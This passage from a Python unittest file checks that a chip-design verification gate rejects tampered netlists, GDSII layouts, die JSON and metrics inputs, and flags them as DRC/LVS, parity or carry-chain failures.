                    f"read_liberty -lib {asic.CMOS130_LIB_PATH}; read_verilog -sv {inv9_sv_p}; hierarchy -check -top inv9_pair; write_json {inv9_nl_p}",
                ],
                check=True,
            )
            inv9_die = asic.place_and_route_cmos_die(
                netlist_json_path=inv9_nl_p,
                top_module="inv9_pair",
                die_id="inv9_pair",
                title="9-Inverter Dual Chain LVS Probe",
            )
            self.assertEqual(len([ins for ins in inv9_die["instances"] if ins["cell"] == "INV_X1"]), 18)
            inv9_gds_p = Path(td2) / "inv9_pair.gds"
            inv9_die_p = Path(td2) / "inv9_pair_die.json"
            inv9_gds_p.write_bytes(asic.write_gdsii_bytes(inv9_die))
            inv9_die_p.write_text(json.dumps(inv9_die), encoding="utf-8")
            self.assertTrue(
                evaluate_silicon_gate(sv_path=inv9_sv_p, gds_path=inv9_gds_p, die_json_path=inv9_die_p)["passed"]
            )

            # Swap primary outputs `y` and `z` in the gate netlist body while keeping port header `(a, b, y, z)`
            hdr_end_i = inv9_gv_txt.index(";") + 1
            body_swapped = (
                inv9_gv_txt[hdr_end_i:]
                .replace("y", "__TMP_SWAP_Y__")
                .replace("z", "y")
                .replace("__TMP_SWAP_Y__", "z")
            )
            inv9_swapped_p = Path(td2) / "inv9_swapped.v"
            inv9_swapped_p.write_text(inv9_gv_txt[:hdr_end_i] + body_swapped, encoding="utf-8")
            res_inv9_swap = evaluate_silicon_gate(
                sv_path=inv9_swapped_p,
                gds_path=inv9_gds_p,
                die_json_path=inv9_die_p,
            )
            self.assertFalse(res_inv9_swap["passed"])
            self.assertEqual(res_inv9_swap["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 12) [Round-38] Dropped `gate_dag.cells[-1]` on cut VIA1 wafer, split VSS trunk + split `power_rails`
            #     (even without `core_bbox_nm`), common-clock DFF 1-cycles vs 2-cycle (`Q=(r,s), D=(r,s)` vs `D=(s,r)`),
            #     12-deep nested `stages`, non-clobbered `split_audit.leakage_count`, 2D `[1:0][0:0] y` partial floating `y[1]`,
            #     and ternary packed port `input [1:0][(1?3:7):0] a` width=8
            cut_ir_gds38 = ir_cut_via1(raw_ir_gds)
            trunc_dag_vp38 = {
                **ir_vp,
                "gate_dag": {**ir_vp["gate_dag"], "cells": list(ir_vp["gate_dag"]["cells"][:-1])},
            }
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(trunc_dag_vp38, cut_ir_gds38)

            no_core_split_vp38 = dict(spoof_split_vp)
            no_core_split_vp38.pop("core_bbox_nm", None)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(no_core_split_vp38, split_vss_gds)

            ir_die_full38 = json.loads((m3_dies / "ir_pulse_ai_core.json").read_text(encoding="utf-8"))
            spoof_ir_die38 = {
                **ir_die_full38,
                "power_rails": [
                    pr
                    for pr in ir_die_full38["power_rails"]
                    if not (pr.get("layer") == "MET3" and pr.get("net") == "VSS")
                ]
                + [
                    {"net": "VSS", "layer": "MET3", "row": -1, "bbox": [6040, 6880, 6400, 20000]},
                    {"net": "VSS", "layer": "MET3", "row": -1, "bbox": [6040, 20200, 6400, 36800]},
                ],
            }
            spoof_ir_die38.pop("core_bbox_nm", None)
            p_split_vss_gds38 = Path(td2) / "r38_split_vss.gds"
            p_split_vss_die38 = Path(td2) / "r38_split_vss_die.json"
            p_split_vss_gds38.write_bytes(split_vss_gds)
            p_split_vss_die38.write_text(json.dumps(spoof_ir_die38), encoding="utf-8")
            res_split_vss38 = evaluate_silicon_gate(gds_path=p_split_vss_gds38, die_json_path=p_split_vss_die38)
            self.assertFalse(res_split_vss38["passed"])
            self.assertEqual(res_split_vss38["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # Common-clock DFF 2x1-cycle `Q=(r,s), D=(r,s)` vs 2-cycle `Q=(r,s), D=(s,r)` feeding symmetric XOR2_X1
            dff_self_v = (
                "module dff_sym(input wire clk, output wire y);\n"
                "  wire r, s;\n"
                "  DFF_P u0 (.CLK(clk), .D(r), .Q(r));\n"
                "  DFF_P u1 (.CLK(clk), .D(s), .Q(s));\n"
                "  XOR2_X1 ux (.A(r), .B(s), .Y(y));\n"
                "endmodule\n"
            )
            dff_cross_v = (
                "module dff_sym(input wire clk, output wire y);\n"
                "  wire r, s;\n"
                "  DFF_P u0 (.CLK(clk), .D(s), .Q(r));\n"
                "  DFF_P u1 (.CLK(clk), .D(r), .Q(s));\n"
                "  XOR2_X1 ux (.A(r), .B(s), .Y(y));\n"
                "endmodule\n"
            )
            p_dff_self = Path(td2) / "r38_dff_self.v"
            p_dff_cross = Path(td2) / "r38_dff_cross.v"
            p_dff_nl = Path(td2) / "r38_dff_nl.json"
            p_dff_self.write_text(dff_self_v, encoding="utf-8")
            p_dff_cross.write_text(dff_cross_v, encoding="utf-8")
            subprocess.run(
                [
                    "/opt/homebrew/bin/yosys",
                    "-q",
                    "-p",
                    f"read_liberty -lib {asic.CMOS130_LIB_PATH}; read_verilog -sv {p_dff_self}; hierarchy -check -top dff_sym; write_json {p_dff_nl}",
                ],
                check=True,
            )
            dff_die38 = asic.place_and_route_cmos_die(
                netlist_json_path=p_dff_nl,
                top_module="dff_sym",
                die_id="dff_sym",
                title="DFF 1-Cycle vs 2-Cycle LVS Probe",
            )
            p_dff_gds38 = Path(td2) / "r38_dff_sym.gds"
            p_dff_die38 = Path(td2) / "r38_dff_sym.json"
            p_dff_gds38.write_bytes(asic.write_gdsii_bytes(dff_die38))
            p_dff_die38.write_text(json.dumps(dff_die38), encoding="utf-8")
            self.assertTrue(evaluate_silicon_gate(sv_path=p_dff_self, gds_path=p_dff_gds38, die_json_path=p_dff_die38)["passed"])
            res_dff_mismatch = evaluate_silicon_gate(sv_path=p_dff_cross, gds_path=p_dff_gds38, die_json_path=p_dff_die38)
            self.assertFalse(res_dff_mismatch["passed"])
            self.assertEqual(res_dff_mismatch["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            deep_stages38: dict[str, object] = {"dsp_count": 1}
            for _ in range(12):
                deep_stages38 = {"stages": [deep_stages38]}
            diag_deep38 = diagnose_silicon_bottleneck(deep_stages38)
            self.assertFalse(diag_deep38.passed)
            self.assertEqual(diag_deep38.regime, REGIME_DSP_MULTIPLIER_TRAP)

            res_leak_keep38 = evaluate_silicon_gate(
                dataset=generate_demo_burst_dataset(seed=11),
                metrics={"split_audit": {"leakage_count": 1}},
            )
            self.assertFalse(res_leak_keep38["passed"])
            self.assertEqual(res_leak_keep38["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            self.assertEqual(
                diagnose_silicon_bottleneck("module m(input a,output [1:0][0:0] y);assign y[0]=a;endmodule\n").regime,
                REGIME_PHYSICAL_DRC_LVS_VIOLATION,
            )
            self.assertEqual(
                diagnose_silicon_bottleneck(
                    "module m(input a,b,output [1:0][0:0] y);assign y[0]=a;assign y[1]=b;endmodule\n"
                ).regime,
                REGIME_TAPEOUT_READY,
            )

            ports_tern38 = parse_sv_module_ports(
                "module m(input [1:0][(1?3:7):0] a, output y); assign y = a[0][0]; endmodule\n"
            )
            self.assertEqual(ports_tern38["inputs"][0]["width"], 8)

            # 13) [Round-39] Reassigned `gate_dag.cells[99][1] = 1` on cut wafer, `output_buses.bit_vote`
            #     spoof, 6-DFF circulant `C_6` vs `C_3+C_3` 1-IR LVS, raw-GDS coordinate `52241 > 52240` outside PRBOUNDARY,
            #     `{"model": {"stages": [{"dsp_count": 1}]}}`, 129-deep mixed dict/list container cap, `==` inside port range
            #     `[(1==1?3:7):0]`, `+:`/`-:` indexed part-select partial floating check, and `{y, y}` concat multi-driver
            reassigned_cells39 = [list(r) for r in ir_vp["gate_dag"]["cells"]]
            reassigned_cells39[99][1] = 1
            reassigned_vp39 = {
                **ir_vp,
                "gate_dag": {**ir_vp["gate_dag"], "cells": reassigned_cells39},
            }
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(reassigned_vp39, cut_ir_gds38)

            spoof_outbus_vp39 = {
                **ir_vp,
                "gate_dag": {
                    **ir_vp["gate_dag"],
                    "output_buses": {**ir_vp["gate_dag"]["output_buses"], "bit_vote": [125]},
                },
            }
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(spoof_outbus_vp39, raw_ir_gds)

            oob_ir_gds39 = ir_outside_die(raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, oob_ir_gds39)
            p_oob_gds39 = Path(td2) / "r39_oob_coord.gds"
            p_oob_die39 = Path(td2) / "r39_oob_die.json"
            p_oob_gds39.write_bytes(oob_ir_gds39)
            p_oob_die39.write_text(json.dumps(ir_die_full38), encoding="utf-8")
            res_oob39 = evaluate_silicon_gate(gds_path=p_oob_gds39, die_json_path=p_oob_die39)
            self.assertFalse(res_oob39["passed"])
            self.assertEqual(res_oob39["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            def _circ6_verilog(step_k: int) -> str:
                lines_c = [
                    "module circ6(input wire clk, output wire y);",
                    "  wire q0, q1, q2, q3, q4, q5, d0, d1, d2, d3, d4, d5;",
                    "  INV_X1 u_inv (.A(clk), .Y(y));",
                ]
                for i_c in range(6):
                    lines_c.append(
                        f"  XOR2_X1 ux{i_c} (.A(q{(i_c - step_k) % 6}), .B(q{(i_c + step_k) % 6}), .Y(d{i_c}));"
                    )
                    lines_c.append(f"  DFF_P uf{i_c} (.CLK(clk), .D(d{i_c}), .Q(q{i_c}));")
                lines_c.append("endmodule\n")
                return "\n".join(lines_c)

            p_c6_k1 = Path(td2) / "r39_circ6_k1.v"
            p_c6_k2 = Path(td2) / "r39_circ6_k2.v"
            p_c6_nl = Path(td2) / "r39_circ6_nl.json"
            p_c6_k1.write_text(_circ6_verilog(1), encoding="utf-8")
            p_c6_k2.write_text(_circ6_verilog(2), encoding="utf-8")
            subprocess.run(
                [
                    "/opt/homebrew/bin/yosys",
                    "-q",
                    "-p",
                    f"read_liberty -lib {asic.CMOS130_LIB_PATH}; read_verilog -sv {p_c6_k1}; hierarchy -check -top circ6; write_json {p_c6_nl}",
                ],
                check=True,
            )
            c6_die39 = asic.place_and_route_cmos_die(
                netlist_json_path=p_c6_nl,
                top_module="circ6",
                die_id="circ6",
                title="6-DFF Circulant C6 vs C3+C3 LVS Probe",
            )
            p_c6_gds39 = Path(td2) / "r39_circ6.gds"
            p_c6_die39 = Path(td2) / "r39_circ6.json"
            p_c6_gds39.write_bytes(asic.write_gdsii_bytes(c6_die39))
            p_c6_die39.write_text(json.dumps(c6_die39), encoding="utf-8")
            self.assertTrue(evaluate_silicon_gate(sv_path=p_c6_k1, gds_path=p_c6_gds39, die_json_path=p_c6_die39)["passed"])
            res_c6_mis = evaluate_silicon_gate(sv_path=p_c6_k2, gds_path=p_c6_gds39, die_json_path=p_c6_die39)
            self.assertFalse(res_c6_mis["passed"])
            self.assertEqual(res_c6_mis["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            diag_model_dsp39 = diagnose_silicon_bottleneck({"model": {"stages": [{"dsp_count": 1}]}})
            self.assertFalse(diag_model_dsp39.passed)
            self.assertEqual(diag_model_dsp39.regime, REGIME_DSP_MULTIPLIER_TRAP)

            nested_129: dict[str, Any] = {}
            for _ in range(64):
                nested_129 = {"x": [nested_129]}
            with self.assertRaises(ValueError):
                diagnose_silicon_bottleneck(nested_129)
            self.assertFalse(evaluate_silicon_gate(metrics=nested_129)["passed"])

            ports_eq39 = parse_sv_module_ports(
                "module m(input [(1==1?3:7):0] a, output y); assign y = a[0]; endmodule\n"
            )
            self.assertEqual(ports_eq39["inputs"][0]["name"], "a")
            self.assertEqual(ports_eq39["inputs"][0]["width"], 4)

            self.assertEqual(
                diagnose_silicon_bottleneck(
                    "module m(input a, output [1:0][1:0] y); assign y[0][0+:1] = a; endmodule\n"
                ).regime,
                REGIME_PHYSICAL_DRC_LVS_VIOLATION,
            )
            self.assertEqual(
                diagnose_silicon_bottleneck(
                    "module m(input [1:0] a, b, output [1:0][1:0] y); assign y[0][0+:2] = a; assign y[1][1-:2] = b; endmodule\n"
                ).regime,
                REGIME_TAPEOUT_READY,
            )
            self.assertEqual(
                diagnose_silicon_bottleneck("module m(output y); assign {y, y} = 2'b10; endmodule\n").regime,
                REGIME_PHYSICAL_DRC_LVS_VIOLATION,
            )

            # 14) [Round-40] `ifdef SYNTHESIS` / `ifndef SYNTHESIS` multiplier, unverified 0-row `vvp`
            #     (`mutant_kill_rate == 0.0`), whitespace-padded `"holdout "` accuracy parity, and out-of-order LIBNAME
            for synth_mul_sv40 in (
                "module m(input [7:0] a,b,output [15:0] y);\n`ifdef SYNTHESIS\nassign y=a*b;\n`else\nassign y=a^b;\n`endif\nendmodule\n",
                "module m(input [7:0] a,b,output [15:0] y);\n`ifndef SYNTHESIS\nassign y=a*b;\n`else\nassign y=a^b;\n`endif\nendmodule\n",
            ):
                self.assertEqual(
                    evaluate_silicon_gate(metrics={"sv_source": synth_mul_sv40})["regime"],
                    REGIME_DSP_MULTIPLIER_TRAP,
                )

            res_unver_vvp40 = evaluate_silicon_gate(metrics={"vvp": {"verified": False, "rows_tested": 0}})
            self.assertFalse(res_unver_vvp40["passed"])
            self.assertEqual(res_unver_vvp40["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)
            self.assertEqual(res_unver_vvp40["metrics"]["mutant_kill_rate"], 0.0)

            ds_pad40 = [
                {"split": t, "group_id": g, "features": {"x": 0}, "label": y}
                for g, t, y in zip("abcd", ["train", "val", "holdout", "holdout "], [0, 0, 0, 1])
            ]
            ds_clean40 = [
                {"split": t, "group_id": g, "features": {"x": 0}, "label": y}
                for g, t, y in zip("abcd", ["train", "val", "holdout", "holdout"], [0, 0, 0, 1])
            ]
            r_pad40 = compile_dataset_to_logicnet_sv(ds_pad40, verify_vvp=False)
            r_cln40 = compile_dataset_to_logicnet_sv(ds_clean40, verify_vvp=False)
            self.assertEqual(r_pad40["accuracy"], r_cln40["accuracy"])
            self.assertEqual(r_pad40["accuracy"]["holdout"], 0.5)

            swapped_hdr_gds40 = raw_ir_gds[:6] + raw_ir_gds[34:56] + raw_ir_gds[6:34] + raw_ir_gds[56:]
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, swapped_hdr_gds40)

            # 15) [Round-41] Top-level flat unverified/0-row metrics, asymmetric `ifndef SYNTHESIS \n endmodule`,
            #     `group_key="split"` rejection, and reversed GDSII BOUNDARY `DATATYPE`-before-`LAYER` rejection
            res_flat_unver41 = evaluate_silicon_gate(metrics={"verified": False, "rows_tested": 0, "mismatches": 0})
            self.assertFalse(res_flat_unver41["passed"])
            self.assertEqual(res_flat_unver41["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            diag_unclosed_syn41 = diagnose_silicon_bottleneck("module m;\n`ifndef SYNTHESIS\nendmodule\n`endif")
            self.assertFalse(diag_unclosed_syn41.passed)
            self.assertEqual(diag_unclosed_syn41.regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            rows_gks41 = [
                {"group_id": "a", "split": sp_t, "features": {"x": 1}, "label": 0}
                for sp_t in ("train", "val", "holdout")
            ]
            with self.assertRaises(ValueError):
                compile_dataset_to_logicnet_sv(rows_gks41, group_key="split", verify_vvp=False)

            b_idx_0800 = raw_ir_gds.index(b"\x00\x04\x08\x00")
            swapped_el_gds41 = (
                raw_ir_gds[: b_idx_0800 + 4]
                + raw_ir_gds[b_idx_0800 + 10 : b_idx_0800 + 16]
                + raw_ir_gds[b_idx_0800 + 4 : b_idx_0800 + 10]
                + raw_ir_gds[b_idx_0800 + 16 :]
            )
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, swapped_el_gds41)

            # 16) [Round-42] `{"gate_vvp_vectors": 0}`, `group_key="bucket"` split aliasing,
            #     and `258`-stage `MUX2_X1` `A`/`S` pin-swap LVS separation
            res_zero_gvec42 = evaluate_silicon_gate(metrics={"gate_vvp_vectors": 0})
            self.assertFalse(res_zero_gvec42["passed"])
            self.assertEqual(res_zero_gvec42["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            rows_bkt42 = [
                {"group_id": "a", "bucket": sp_t, "split": sp_t, "features": {"x": idx_b}, "label": idx_b % 2}
                for idx_b, sp_t in enumerate(("train", "train", "val", "holdout"))
            ]
            with self.assertRaises(ValueError):
                compile_dataset_to_logicnet_sv(rows_bkt42, group_key="bucket", verify_vvp=False)

            from silicon_foundry.foundry import _compute_cmos130_wl_ir_sig

            def _mux_ring_42(k_step: int) -> list[tuple[str, dict[str, int]]]:
                return [
                    cell_it
                    for i_r in range(258)
                    for cell_it in (
                        ("DFF_P", {"CLK": 999, "D": i_r + 258, "Q": i_r}),
                        (
                            "MUX2_X1",
                            {
                                "Y": i_r + 258,
                                "A": (i_r + k_step) % 258,
                                "S": (i_r + 130 - k_step) % 258,
                                "B": (i_r - 1) % 258,
                            },
                        ),
                    )
                ]

            self.assertNotEqual(
                _compute_cmos130_wl_ir_sig(_mux_ring_42(1), {999: {"clk"}}),
                _compute_cmos130_wl_ir_sig(_mux_ring_42(129), {999: {"clk"}}),
            )

            # 17) [Round-43] Semantic parity/mutant failure metrics (`vector_count: 0`, `mismatch_count: 2`,
            #     `gate_vvp_verified: false`, `killed_mutants: 0`), nullable `episode_id=[7,8,None,7]`, and `ring(7)` vs `ring(13)`
            for bad_m43 in (
                {"vvp": {"vector_count": 0}},
                {"vvp": {"vector_count": 64, "mismatch_count": 2}},
                {"gate_vvp_verified": False},
                {"total_mutants": 1, "killed_mutants": 0, "kill_rate": 0, "all_killed": False},
            ):
                r_m43 = evaluate_silicon_gate(metrics=bad_m43)
                self.assertFalse(r_m43["passed"], bad_m43)
                self.assertEqual(r_m43["regime"], REGIME_BIT_EXACT_PARITY_DRIFT, bad_m43)

            rows_ep43 = [
                {"group_id": g_c, "split": s_c, "episode_id": e_c, "features": {"x": ix_c}, "label": ix_c % 2}
                for ix_c, (g_c, s_c, e_c) in enumerate(zip("abcd", ("train", "train", "val", "holdout"), (7, 8, None, 7)))
            ]
            with self.assertRaises(ValueError):
                compile_dataset_to_logicnet_sv(rows_ep43, verify_vvp=False)

            def _coprime_ring_43(k_step: int) -> list[tuple[str, dict[str, int]]]:
                return [
                    c_it
                    for i_r in range(258)
                    for c_it in (
                        ("DFF_P", {"CLK": 999, "D": i_r + 258, "Q": i_r}),
                        ("MUX2_X1", {"Y": i_r + 258, "A": (i_r + k_step) % 258, "S": (i_r + 20 - k_step) % 258, "B": (i_r + 1) % 258}),
                    )
                ]

            self.assertNotEqual(
                _compute_cmos130_wl_ir_sig(_coprime_ring_43(7), {999: {"clk"}}),
                _compute_cmos130_wl_ir_sig(_coprime_ring_43(13), {999: {"clk"}}),
            )

            # 18) [Round-44] M2 `parity_and_mutants` (`streaming_mismatches`, `total_mutants_tested`,
            #     `total_mutants_killed`), touching MET1 VDD-to-VSS rail edge short, and order-invariant `device_id` cohort check
            r_pm44 = evaluate_silicon_gate(
                metrics={
                    "parity_and_mutants": {
                        "streaming_mismatches": 1,
                        "total_mutants_tested": 2,
                        "total_mutants_killed": 1,
                    }
                }
            )
            self.assertFalse(r_pm44["passed"])
            self.assertEqual(r_pm44["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)
            self.assertEqual(r_pm44["metrics"]["vvp_mismatches"], 1)
            self.assertAlmostEqual(r_pm44["metrics"]["mutant_kill_rate"], 0.5)

            ra_44 = {"split": "val", "group_id": "a", "features": {"x": 0}, "label": 0}
            rb_44 = {"split": "train", "group_id": "b", "device_id": "D", "features": {"x": 1}, "label": 1}
            rc_44 = {"split": "holdout", "group_id": "c", "device_id": "D", "features": {"x": 2}, "label": 0}
            for ord_44 in ([ra_44, rb_44, rc_44], [rb_44, ra_44, rc_44]):
                self.assertFalse(evaluate_silicon_gate(dataset=ord_44)["passed"])

            touching_vdd_vss_gds44 = Path(td2) / "r44_touching_vdd_vss_edge.gds"
            touching_vdd_vss_gds44.write_bytes(
                raw_ir_gds[:-8]
                + _make_gds_box_elem(m1_ly, m1_dt, 6680, 9520, 45560, 9600)
                + _make_gds_box_elem(m1_ly, m1_dt, 6680, 9600, 45560, 9680)
                + raw_ir_gds[-8:]
            )
            touching_die44 = json.loads((m3_dies / "ir_pulse_ai_core.json").read_text(encoding="utf-8"))
            touching_die44["power_rails"] = [
                *list(touching_die44["power_rails"]),
                {"net": "VDD", "layer": "MET1", "row": 0, "bbox": [6680, 9520, 45560, 9600]},
                {"net": "VSS", "layer": "MET1", "row": 1, "bbox": [6680, 9600, 45560, 9680]},
            ]
            touching_die_p44 = Path(td2) / "r44_touching_vdd_vss_edge.json"
            touching_die_p44.write_text(json.dumps(touching_die44), encoding="utf-8")
            r_touch44 = evaluate_silicon_gate(gds_path=touching_vdd_vss_gds44)
            self.assertFalse(r_touch44["passed"])
            self.assertEqual(r_touch44["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 19) [Round-45] Duplicate JSON keys (`{"dsp_count":1,"dsp_count":0}` -> exit 2 + DSP_MULTIPLIER_TRAP),
            #     `mutant_mismatches: 1` (exit 0) vs `mutant_mismatches: 0` (exit 2), float `episode_id=7.0` leakage,
            #     unary reduction `x - |y` carry count, stripped FEOL `POLY (66,20)`, and isolated MET3 PDN trunks
            proc_dup_dsp = subprocess.run(
                [sys.executable, "-B", "-m", "silicon_foundry", "gate", "--metrics", "/dev/stdin"],
                input='{"dsp_count":1,"dsp_count":0}',
                cwd=str(ROOT),
                capture_output=True,
                text=True,
            )
            self.assertEqual(proc_dup_dsp.returncode, 2)
            self.assertEqual(json.loads(proc_dup_dsp.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            proc_mut_mm_ok = subprocess.run(
                [sys.executable, "-B", "-m", "silicon_foundry", "gate", "--metrics", "/dev/stdin"],
                input='{"vvp":{"mismatches":0,"mutant_killed":true,"mutant_mismatches":1}}',
                cwd=str(ROOT),
                capture_output=True,
                text=True,
            )
            self.assertEqual(proc_mut_mm_ok.returncode, 0, proc_mut_mm_ok.stdout)
            self.assertEqual(json.loads(proc_mut_mm_ok.stdout)["regime"], REGIME_TAPEOUT_READY)

            r_mut_mm_zero = evaluate_silicon_gate(metrics={"vvp": {"mismatches": 0, "mutant_mismatches": 0}})
            self.assertFalse(r_mut_mm_zero["passed"])
            self.assertEqual(r_mut_mm_zero["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            self.assertEqual(
                scan_sv_source("module m(input [7:0] x, y, output [7:0] d); assign d = x - |y; endmodule")["carry_chain_ops"],
                1,
            )
            self.assertFalse(
                evaluate_silicon_gate(
                    dataset=[
                        {"split": "train", "group_id": "t", "episode_id": 7.0, "features": {"x": 1}, "label": 0},
                        {"split": "holdout", "group_id": "h", "episode_id": 7.0, "features": {"x": 2}, "label": 1},
                    ]
                )["passed"]
            )

            import asic.gdsii as _asic_gds45

            unstitched_die45 = json.loads((m3_dies / "logicnet_core.json").read_text(encoding="utf-8"))
            unstitched_die45["power_rails"] = [
                pr for pr in unstitched_die45["power_rails"] if pr.get("layer") in ("MET1", "MET3")
            ]
            unstitched_gds_p45 = Path(td2) / "r45_unstitched_pdn.gds"
            unstitched_json_p45 = Path(td2) / "r45_unstitched_pdn.json"
            unstitched_gds_p45.write_bytes(_asic_gds45.write_gdsii_bytes(unstitched_die45))
            unstitched_json_p45.write_text(json.dumps(unstitched_die45), encoding="utf-8")
            r_unstitched45 = evaluate_silicon_gate(gds_path=unstitched_gds_p45, die_json_path=unstitched_json_p45)
            self.assertFalse(r_unstitched45["passed"])
            self.assertEqual(r_unstitched45["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 20) [Round-46] Contradictory mutant counts, survived mutant records, uppercase metric keys,
            #     `drc.verified: false`, `lvs_passed: false`, `sv_source` carry-chain adders, `x - -1` carry subtractor,
            #     and `INV_X1` `POLY[0]` gate-finger deletion in `evaluate_silicon_gate`
            for raw_j46, exp_reg46 in (
                ('{"total_mutants":1,"killed_mutants":2}', REGIME_BIT_EXACT_PARITY_DRIFT),
                ('{"mutants":[{"mutant":"m","status":"survived","mismatch_count":0}]}', REGIME_BIT_EXACT_PARITY_DRIFT),
                ('{"vvp":{"MISMATCHES":1}}', REGIME_BIT_EXACT_PARITY_DRIFT),
                ('{"drc":{"verified":false}}', REGIME_PHYSICAL_DRC_LVS_VIOLATION),
                ('{"lvs_passed":false}', REGIME_PHYSICAL_DRC_LVS_VIOLATION),
                (
                    '{"sv_source":"module m(input [7:0] a,b,c,d,e,f,g,h,output [10:0] y);assign y=a+b+c+d+e+f+g+h;endmodule"}',
                    REGIME_CARRY_CHAIN_BLOAT,
                ),
                (
                    '{"sv_source":"module m(input [7:0] x,output [7:0] y);assign y=x - -1;endmodule"}',
                    REGIME_CARRY_CHAIN_BLOAT,
                ),
                ('{"DSP_COUNT":1,"mismatches":0,"MISMATCHES":1}', REGIME_DSP_MULTIPLIER_TRAP),
            ):
                p46 = subprocess.run(
                    [sys.executable, "-B", "-m", "silicon_foundry", "gate", "--metrics", "/dev/stdin"],
                    input=raw_j46,
                    cwd=str(ROOT),
                    capture_output=True,
                    text=True,
                )
                self.assertEqual(p46.returncode, 2, f"{raw_j46} -> {p46.stdout}")
                out46 = json.loads(p46.stdout)
                self.assertFalse(out46["passed"], raw_j46)
                self.assertEqual(out46["regime"], exp_reg46, raw_j46)

            import copy as _cp46

            die_ln46 = json.loads((m3_dies / "logicnet_core.json").read_text(encoding="utf-8"))
            q_ln46 = _cp46.deepcopy(die_ln46)
            del q_ln46["cell_macros"]["INV_X1"]["polygons"]["POLY"][0]
            p_no_gf_gds46 = Path(td2) / "r46_no_inv_gf.gds"
            p_no_gf_gds46.write_bytes(_asic_gds45.write_gdsii_bytes(q_ln46))
            r_no_gf46 = evaluate_silicon_gate(gds_path=p_no_gf_gds46, die_json_path=m3_dies / "logicnet_core.json")
            self.assertFalse(r_no_gf46["passed"])
            self.assertEqual(r_no_gf46["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 21) [Round-47] `survived: true` top-level mutant record, `drc.errors: ["short"]` list,
            #     `mutants` array vs `killed_mutants: 2` contradiction, `NOR2_X1 -> NAND2_X1` opcode swap in `gate_dag.cells`,
            #     whitespace-padded HTML `id="cvSilicon3D "` / `id="cvWafer3D "`, and `INV_X1` `POLY[0]` diffusion bridge!
            for raw_j47, exp_reg47 in (
                ('{"mutant":"m","survived":true}', REGIME_BIT_EXACT_PARITY_DRIFT),
                ('{"drc":{"errors":["short"]}}', REGIME_BIT_EXACT_PARITY_DRIFT),
                ('{"mutants":[{"killed":true}],"killed_mutants":2}', REGIME_BIT_EXACT_PARITY_DRIFT),
            ):
                p47 = subprocess.run(
                    [sys.executable, "-B", "-m", "silicon_foundry", "gate", "--metrics", "/dev/stdin"],
                    input=raw_j47,
                    cwd=str(ROOT),
                    capture_output=True,
                    text=True,
                )
                self.assertEqual(p47.returncode, 2, f"{raw_j47} -> {p47.stdout}")
                out47 = json.loads(p47.stdout)
                self.assertFalse(out47["passed"], raw_j47)
                self.assertEqual(out47["regime"], exp_reg47, raw_j47)

            q_bridge47 = _cp46.deepcopy(die_ln46)
            q_bridge47["cell_macros"]["INV_X1"]["polygons"]["POLY"][0] = [415, 240, 545, 1880]
            p_bridge_gds47 = Path(td2) / "r47_inv_bridge.gds"
            p_bridge_gds47.write_bytes(_asic_gds45.write_gdsii_bytes(q_bridge47))
            r_br47 = evaluate_silicon_gate(gds_path=p_bridge_gds47, die_json_path=m3_dies / "logicnet_core.json")
            self.assertFalse(r_br47["passed"])
            self.assertEqual(r_br47["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            ln_vp47 = json.loads((m3_dies / "logicnet_core_view.json").read_text(encoding="utf-8"))
            ln_gds47 = (m3_dies / "logicnet_core.gds").read_bytes()
            clean_w47 = compile_wafer_3d_html(ln_vp47, ln_gds47)
            self.assertTrue(verify_wafer_3d_html(clean_w47)["passed"])
            self.assertFalse(verify_wafer_3d_html(clean_w47.replace('id="cvWafer3D"', 'id="cvWafer3D "', 1))["passed"])

            mut_vp47 = _cp46.deepcopy(ln_vp47)
            mut_vp47["gate_dag"]["cells"][0][0] = 4 if mut_vp47["gate_dag"]["cells"][0][0] != 4 else 5
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(mut_vp47, ln_gds47)

            import export_studio as _es47

            studio_p47 = ROOT / "build" / "silicon-studio.html"
            if studio_p47.is_file():
                st_txt47 = studio_p47.read_text(encoding="utf-8")
                self.assertFalse(_es47.verify_silicon_studio_html(st_txt47.replace('id="cvSilicon3D"', 'id="cvSilicon3D "', 1))["passed"])

            # 22) [Round-48] Top-level FEOL `POLY` short in wafer GDS, truncated `gate_dag.max_net_id`,
            #     `status: "survived"` + `total_mutants: 1`, `drc.error_list`, `vvp.status: "unverified"`,
            #     `currentColor` inline body background, `#(parameter N=8)(... d=x-y-z)` carry, and 64-bit JSON BigInt safety!
            for raw_j48 in (
                '{"mutant":"m","status":"survived","total_mutants":1,"killed_mutants":1}',
                '{"drc":{"error_list":["short"]}}',
                '{"vvp":{"status":"unverified"}}',
                '{"sv_source":"module m #(parameter N=8)(input [N-1:0] x,y,z,output wire [N-1:0] d=x-y-z);endmodule"}',
            ):
                p48 = subprocess.run(
                    [sys.executable, "-B", "-m", "silicon_foundry", "gate", "--metrics", "/dev/stdin"],
                    input=raw_j48,
                    cwd=str(ROOT),
                    capture_output=True,
                    text=True,
                )
                self.assertEqual(p48.returncode, 2, f"{raw_j48} -> {p48.stdout}")
                self.assertFalse(json.loads(p48.stdout)["passed"], raw_j48)

            top_p_rec48 = bytearray()
            _asic_gds45._emit_boundary_rect(top_p_rec48, 66, 20, 11100, 15150, 11700, 15250)
